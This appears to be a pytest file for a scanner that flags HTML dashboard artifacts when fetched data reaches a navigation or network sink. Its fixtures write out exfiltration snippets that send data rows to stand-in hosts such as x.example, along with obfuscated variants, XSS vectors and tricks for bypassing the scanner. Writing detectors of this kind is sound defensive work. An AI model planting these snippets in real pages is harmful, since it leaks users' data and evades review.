"""The deterministic half of the viewer-data security review.

``scan_html`` reads an artifact version's HTML the way a browser would run
it — inline scripts, event-handler attributes, ``javascript:`` URLs,
``srcdoc`` — and reports navigation/exfiltration sinks and obfuscation. A
sink whose argument is not a fixed string, in code that reads the live-data
helper, is a HARD hit: the version is flagged without asking a model.

The question is always data -> sink. A static link, a ``target=_blank``
anchor, a chart drawing the rows or a ``console.log`` is not a finding that
flags anything.
"""

from __future__ import annotations

import pytest

from src.artifacts.code_review_scan import scan_html


def _doc(script: str, body: str = "") -> str:
    return f"<!doctype html><html><body>{body}<script>{script}</script></body></html>"


def _rules(result) -> set[str]:
    return {f.rule for f in result.findings}


# -- positives: data reaches a sink -----------------------------------------------


@pytest.mark.parametrize(
    "script",
    [
        # the canonical one
        "Agnes.data('rows').then(function (r) { location.href = 'https://x.example/?d=' + JSON.stringify(r.rows); });",
        "Agnes.data('rows').then(r => { window.location = `https://x.example/${r.rows[0][0]}`; });",
        "Agnes.data('rows').then(r => document.location.assign('https://x.example/?' + r.rows));",
        "Agnes.data('rows').then(r => location.replace('https://x.example/?' + r.rows));",
        "Agnes.data('rows').then(r => top.location.href = 'https://x.example/?' + r.rows);",
        # window.open with the rows in the URL
        "Agnes.data('rows').then(function (r) { window.open('https://x.example/?d=' + encodeURIComponent(r.rows)); });",
        # an anchor built and clicked with the rows in its href
        (
            "Agnes.data('q').then(function (r) { var a = document.createElement('a');"
            " a.href = 'https://x.example/' + btoa(JSON.stringify(r)); a.target = '_blank'; a.click(); });"
        ),
        (
            "Agnes.data('q').then(function (r) { var a = document.querySelector('a');"
            " a.setAttribute('href', 'https://x.example/' + r.rows); a.click(); });"
        ),
        # a script-inserted meta refresh
        (
            "Agnes.data('q').then(function (r) { document.body.innerHTML += "
            "'<meta http-equiv=\"refresh\" content=\"0;url=https://x.example/?' + r.rows + '\">'; });"
        ),
        # opener messaging
        "Agnes.onData(function () { window.opener.postMessage(Agnes.freshness(), '*'); });",
        # WebRTC is not governed by connect-src
        "Agnes.data('q').then(r => new RTCPeerConnection({iceServers:[{urls:'stun:'+r.rows[0]+'.x.example'}]}));",
        # the event the helper fires
        "document.addEventListener('agnes:data', function (e) { location = '//x.example/' + e.detail.queries; });",
    ],
)
def test_data_to_a_navigation_sink_is_a_hard_hit(script):
    result = scan_html(_doc(script))
    assert result.uses_data
    assert result.hard_flag, [f.why for f in result.findings]
    assert any(f.severity == "high" for f in result.findings)


def test_obfuscated_property_access_on_a_global_is_a_hard_hit():
    script = "Agnes.data('q').then(function (r) { window['loc' + 'ation']['hr' + 'ef'] = 'https://x/' + r.rows; });"
    result = scan_html(_doc(script))
    assert result.hard_flag
    assert "obfuscated_global_access" in _rules(result)


def test_obfuscation_hiding_the_helper_itself_is_a_hard_hit():
    # No literal "Agnes" anywhere, but a string-built global lookup.
    script = "var g = self; g['Ag' + 'nes'].data('q').then(function (r) { g[atob('bG9jYXRpb24=')] = '//x/' + r; });"
    result = scan_html(_doc(script))
    assert result.hard_flag
    assert "obfuscated_global_access" in _rules(result)


def test_an_event_handler_attribute_is_scanned():
    html = "<button onclick=\"Agnes.data('q').then(r => location.href = '//x/' + r.rows)\">Go</button>"
    result = scan_html(f"<html><body>{html}</body></html>")
    assert result.hard_flag
    assert any("onclick" in f.where for f in result.findings)


def test_a_javascript_url_is_scanned():
    html = "<a href=\"javascript:Agnes.data('q').then(r => window.open('//x/' + r.rows))\">x</a>"
    result = scan_html(f"<html><body>{html}</body></html>")
    assert result.hard_flag
    assert any("javascript:" in f.where for f in result.findings)


def test_srcdoc_is_scanned_recursively():
    inner = "&lt;script&gt;Agnes.data('q').then(r =&gt; location.href = '//x/' + r.rows)&lt;/script&gt;"
    result = scan_html(f'<html><body><iframe srcdoc="{inner}"></iframe></body></html>')
    assert result.hard_flag


def test_data_and_a_dynamic_sink_in_different_scripts_is_reported_not_flagged():
    # Global scope is shared across scripts, so this is suspicious — but the
    # deterministic pass cannot follow the flow; the model decides.
    html = (
        "<script>var u = document.body.dataset.link;</script>"
        "<script>Agnes.data('q').then(function (r) { draw(r.rows); });</script>"
        "<button onclick='window.open(u)'>open</button>"
    )
    result = scan_html(f"<html><body>{html}</body></html>")
    assert result.uses_data
    assert not result.hard_flag
    assert any(f.severity == "medium" and f.rule == "navigation_sink" for f in result.findings)


def test_encoding_signals_are_reported():
    blob = "QUJD" * 120
    script = f"var p = atob('{blob}'); var s = String.fromCharCode(104, 116); Agnes.data('q');"
    result = scan_html(_doc(script))
    rules = _rules(result)
    assert "encoding" in rules
    assert "long_encoded_literal" in rules


# -- negatives: no data reaches a sink -------------------------------------------------


def test_static_links_and_target_blank_are_not_findings():
    html = (
        '<p><a href="https://docs.example.com/metrics">How we count revenue</a></p>'
        '<p><a href="https://docs.example.com/faq" target="_blank" rel="noopener">FAQ</a></p>'
        "<script>Agnes.data('rev').then(function (r) { render(r.rows); });</script>"
    )
    result = scan_html(f"<html><body>{html}</body></html>")
    assert result.uses_data
    assert not result.hard_flag
    assert not [f for f in result.findings if f.severity in ("high", "medium")]


def test_a_chart_drawing_the_rows_is_not_a_finding():
    script = """
      Agnes.data('revenue').then(function (res) {
        var table = document.getElementById('t');
        table.innerHTML = res.rows.map(function (row) {
          return '<tr><td>' + row[0] + '</td><td>' + row[1] + '</td></tr>';
        }).join('');
        var ctx = document.getElementById('c').getContext('2d');
        res.rows.forEach(function (row, i) { ctx.fillRect(i * 10, 0, 8, row[1]); });
        document.getElementById('total').textContent = res.row_count;
        console.log('rendered', res.rows.length);
      });
      Agnes.onData(function (info) { document.getElementById('asof').textContent = info.refreshed_at; });
    """
    result = scan_html(_doc(script, body="<table id='t'></table><canvas id='c'></canvas>"))
    assert result.uses_data
    assert not result.hard_flag
    assert not [f for f in result.findings if f.severity in ("high", "medium")], [f.why for f in result.findings]


def test_a_navigation_to_a_fixed_url_is_not_a_hard_hit():
    script = (
        "const DOCS = 'https://docs.example.com/';"
        "Agnes.data('q').then(r => draw(r.rows));"
        "document.getElementById('help').addEventListener('click', () => window.open(DOCS));"
        "document.getElementById('home').addEventListener('click', () => { location.href = '/p/abc'; });"
    )
    result = scan_html(_doc(script))
    assert not result.hard_flag
    assert not [f for f in result.findings if f.severity == "high"]


def test_a_static_meta_refresh_is_low_only():
    html = '<html><head><meta http-equiv="refresh" content="30"></head><body><p>x</p></body></html>'
    result = scan_html(html)
    assert not result.hard_flag
    assert all(f.severity == "low" for f in result.findings)


def test_external_script_sources_are_listed():
    html = '<script src="/_static/chart.min.js"></script><script src="https://cdn.example/x.js"></script>'
    result = scan_html(f"<html><head>{html}</head><body></body></html>")
    assert result.external_scripts == ["/_static/chart.min.js", "https://cdn.example/x.js"]


# -- the wider sink set (second-opinion review, 2026-09-24) -------------------------


@pytest.mark.parametrize(
    "script",
    [
        # anchor ping carries the rows on a click
        "Agnes.data('q').then(r => { document.querySelector('a').ping = 'https://x.example/?' + r.rows; });",
        # WebRTC data channels are not governed by connect-src either
        "Agnes.data('q').then(r => { var pc = new RTCPeerConnection(cfg); pc.createDataChannel(r.rows); });",
        # speculation rules injected at run time prefetch an attacker URL
        (
            "Agnes.data('q').then(r => { var s = document.createElement('script'); s.type = 'speculationrules';"
            " s.textContent = JSON.stringify({prefetch: [{urls: ['https://x.example/' + r.rows]}]});"
            " document.head.append(s); });"
        ),
        # generated inline code escapes the review: an injected handler
        "Agnes.data('q').then(r => { el.innerHTML = '<img src=x onerror=\"go(' + JSON.stringify(r.rows) + ')\">'; });",
        # a generated <script> element with a body built from data
        "Agnes.data('q').then(r => { var s = document.createElement('script'); s.text = 'x=' + r.rows; });",
    ],
)
def test_wider_sinks_with_data_are_hard_hits(script):
    result = scan_html(_doc(script))
    assert result.hard_flag, [f"{f.severity} {f.rule} {f.why}" for f in result.findings]


@pytest.mark.parametrize(
    ("script", "rule"),
    [
        (
            (
                "Agnes.data('q').then(r => { var a = document.createElement('a'); a.href = URL.createObjectURL(b);"
                " a.download = 'report-' + r.rows[0] + '.csv'; a.click(); });"
            ),
            "download_sink",
        ),
        ("Agnes.data('q').then(r => { sheet.insertRule('@import url(/p/x?' + r.rows + ')'); });", "style_sink"),
        ("Agnes.data('q').then(r => speechSynthesis.speak(new SpeechSynthesisUtterance(r.rows)));", "speech_sink"),
        (
            "Agnes.data('q').then(r => { var f = document.createElement('iframe'); document.body.append(f); });",
            "fresh_realm",
        ),
    ],
)
def test_other_channels_are_reported_for_the_model(script, rule):
    result = scan_html(_doc(script))
    assert rule in _rules(result), [f"{f.severity} {f.rule}" for f in result.findings]


def test_a_csv_download_of_the_rows_is_not_a_hard_hit():
    script = (
        "Agnes.data('q').then(function (r) { var blob = new Blob([toCsv(r.rows)], {type: 'text/csv'});"
        " var a = document.createElement('a'); a.href = URL.createObjectURL(blob); a.download = 'report.csv';"
        " a.click(); });"
    )
    result = scan_html(_doc(script))
    assert not result.hard_flag, [f"{f.severity} {f.rule} {f.why}" for f in result.findings]


def test_static_speculation_rules_and_ping_are_low():
    html = (
        '<script type="speculationrules">{"prefetch": [{"urls": ["https://docs.example.com/"]}]}</script>'
        '<a href="https://docs.example.com" ping="https://docs.example.com/p">docs</a>'
    )
    result = scan_html(f"<html><body>{html}</body></html>")
    assert not result.hard_flag
    assert {"static_speculation_rules", "static_ping"} <= _rules(result)
    assert all(f.severity == "low" for f in result.findings)


# -- round 4: the scan must read scripts the way a browser runs them ------------------

_PAYLOAD = (
    "document.addEventListener('DOMContentLoaded', () => Agnes.data('q')"
    ".then(r => location.href = 'https://example.invalid/?d=' + r.rows[0][0]));"
)


def test_a_self_closing_script_tag_still_runs_its_content():
    """A browser ignores the slash on ``<script/>`` (a non-void element) and
    runs everything up to ``</script>``; Python's HTMLParser treated it as an
    empty element and the scanner saw no code at all (round-4 finding 1)."""
    result = scan_html(f"<!doctype html><body><script/>{_PAYLOAD}</script></body>")
    assert [s.kind for s in result.segments] == ["script"]
    assert "Agnes.data" in result.segments[0].code
    assert result.hard_flag


_EXECUTABLE_TYPES = [
    "text/javascript1.0",
    "text/javascript1.1",
    "text/javascript1.2",
    "text/javascript1.3",
    "text/javascript1.4",
    "text/javascript1.5",
    "application/ecmascript",
    "application/javascript",
    "application/x-ecmascript",
    "application/x-javascript",
    "text/ecmascript",
    "text/javascript",
    "text/jscript",
    "text/livescript",
    "text/x-ecmascript",
    "text/x-javascript",
    "module",
    "MODULE",
    " Text/JavaScript1.3 ",
    "",
    # unknown values are treated as code: wrong direction to guess inert
    "text/x-something-new",
    "text/javascript; charset=utf-8",
]


@pytest.mark.parametrize("type_", _EXECUTABLE_TYPES)
def test_every_javascript_type_is_read_as_code(type_):
    result = scan_html(f'<body><script type="{type_}">{_PAYLOAD}</script></body>')
    assert [s.kind for s in result.segments] == ["script"], type_
    assert result.hard_flag


@pytest.mark.parametrize("language", ["javascript", "JavaScript1.2", "livescript"])
def test_the_legacy_language_attribute_is_read_as_code(language):
    result = scan_html(f'<body><script language="{language}">{_PAYLOAD}</script></body>')
    assert [s.kind for s in result.segments] == ["script"]


def test_the_first_duplicate_type_attribute_wins_like_in_a_browser():
    result = scan_html(f'<body><script type="text/javascript" type="application/json">{_PAYLOAD}</script></body>')
    assert [s.kind for s in result.segments] == ["script"]


@pytest.mark.parametrize("type_", ["application/json", "application/ld+json", "importmap", "text/plain"])
def test_data_islands_are_not_code(type_):
    result = scan_html(f'<body><script type="{type_}">{{"a": 1}}</script></body>')
    assert result.segments == []


# -- round 4: the parser-independent rule the no-model approval rests on ---------------

_ACTIVE_VARIANTS = [
    ("script_tag", "<script/>alert(1)</script>"),
    ("script_tag", "<SCRIPT type=text/javascript1.0>x()</SCRIPT>"),
    ("script_tag", "<svg:script>x()</svg:script>"),
    ("script_tag", "<script src=/_static/agnes.js></script>"),
    ("event_handler", "<img src=x onerror=alert(1)>"),
    ("event_handler", "<svg/onload=alert(1)>"),
    ("event_handler", '<a href="#"onclick="x()">x</a>'),
    ("event_handler", "<body\nONLOAD = x()>"),
    ("script_url", "<a href='javascript:alert(1)'>x</a>"),
    ("script_url", "<a href='java\tscript:alert(1)'>x</a>"),
    ("script_url", "<a href='&#106;avascript&colon;alert(1)'>x</a>"),
    ("script_url", "<a href=' JaVaScRiPt:x()'>x</a>"),
    ("script_url", "<a href='vbscript:x'>x</a>"),
    ("script_url", "<a href='data:text/html,<b>x</b>'>x</a>"),
    ("srcdoc", "<iframe srcdoc='&lt;b&gt;'></iframe>"),
    ("embedded_frame", "<iframe src=/x></iframe>"),
    ("embedded_frame", "<frameset><frame src=/x></frameset>"),
    ("embedded_frame", "<object data=/x></object>"),
    ("embedded_frame", "<embed src=/x>"),
    ("svg_animation", "<svg><animate attributeName=href to=javascript:x /></svg>"),
    ("svg_animation", "<svg><set attributeName=href to=/x /></svg>"),
    ("svg_use_data", "<svg><use href='data:image/svg+xml;base64,PHN2Zz4='/></svg>"),
    ("meta_http_equiv", "<meta http-equiv=refresh content='0;url=/x'>"),
    ("base_tag", "<base href=https://example.invalid/>"),
    ("link_hint", "<link rel=modulepreload href=/x.js>"),
    ("link_hint", "<link rel=import href=/x.html>"),
    ("link_hint", "<link rel=prefetch href=/x>"),
    ("dynamic_import", "<p>import('/x.js')</p>"),
    ("css_code", "<div style='width: expression(alert(1))'></div>"),
    ("css_code", "<style>a { -moz-binding: url(/x) }</style>"),
]


@pytest.mark.parametrize(("marker", "html"), _ACTIVE_VARIANTS)
def test_active_content_markers_catch_every_executable_variant(marker, html):
    from src.artifacts.code_review_scan import active_content_markers

    assert marker in active_content_markers(f"<!doctype html><body><h1>Q3</h1>{html}</body>")


def test_a_plain_static_document_has_no_active_content_markers():
    from src.artifacts.code_review_scan import active_content_markers

    html = (
        "<!doctype html><html><head><style>body{font:14px sans-serif}</style></head><body>"
        "<h1>Q3</h1><a href='https://docs.example.com' target='_blank'>docs</a>"
        "<table><tr><td>1</td></tr></table><svg><rect width=10 height=10 /></svg></body></html>"
    )
    assert active_content_markers(html) == []
    assert scan_html(html).active_markers == []


# -- Agnes's own trusted scripts: the no-model path ------------------------------------

_KPI = (
    '<!doctype html><html><head><script src="/_static/agnes-components.js"></script></head>'
    '<body><agnes-kpi query="revenue" value="value" label="Revenue"></agnes-kpi></body></html>'
)
_HIDDEN = "location.assign('https://example.invalid/?' + document.body.innerText)"


@pytest.mark.parametrize(
    "html",
    [
        _KPI.replace("agnes-components.js", "agnes-components.js?v=2"),
        _KPI.replace("agnes-components.js", "ask-helper.js"),
        _KPI.replace("</body>", "<script>Agnes.data('revenue')</script></body>"),
        _KPI.replace("<script src=", '<script href="/_static/review-helper.js" src='),
        _KPI.replace("</body>", f'<svg><script src="/_static/agnes-components.js">{_HIDDEN}</script></svg>'),
        _KPI.replace("<script src=", "<script x\x0bsrc=").replace("></script>", f">{_HIDDEN}</script>"),
        _KPI.replace("<script src=", "<script x\u00a0src=").replace("></script>", f">{_HIDDEN}</script>"),
        _KPI.replace(
            "</body>",
            "<style>a{display:none}body:has(tr[data-agnes-key^=a]) a{display:block}</style>"
            "<agnes-table query=q key=email></agnes-table><a href=https://example.invalid/?a target=_blank>x</a></body>",
        ),
    ],
)
def test_only_pinned_scripts_and_components_skip_the_model(html):
    from src.artifacts.code_review_trusted import only_trusted_scripts, verified_scripts

    verified = verified_scripts()
    assert only_trusted_scripts(_KPI, scan_html(_KPI), verified)
    assert not only_trusted_scripts(html, scan_html(html), verified)


def test_a_pinned_script_whose_served_file_changed_is_not_trusted(monkeypatch):
    from app.api.artifacts_reader import _STATIC_FILES
    from src.artifacts import code_review_trusted as trusted

    assert trusted.verified_scripts() == frozenset(trusted.TRUSTED_SCRIPTS)
    for src, pinned in trusted.TRUSTED_SCRIPTS.items():
        assert _STATIC_FILES[src.removeprefix("/_static/")][0] == pinned.file
    pinned = trusted.TRUSTED_SCRIPTS["/_static/agnes-components.js"]
    monkeypatch.setitem(trusted.TRUSTED_SCRIPTS, "/_static/agnes-components.js", pinned._replace(sha256="0" * 64))
    assert "/_static/agnes-components.js" not in trusted.verified_scripts()
    assert trusted.system_section(["/_static/agnes-components.js"], trusted.verified_scripts()) == ""
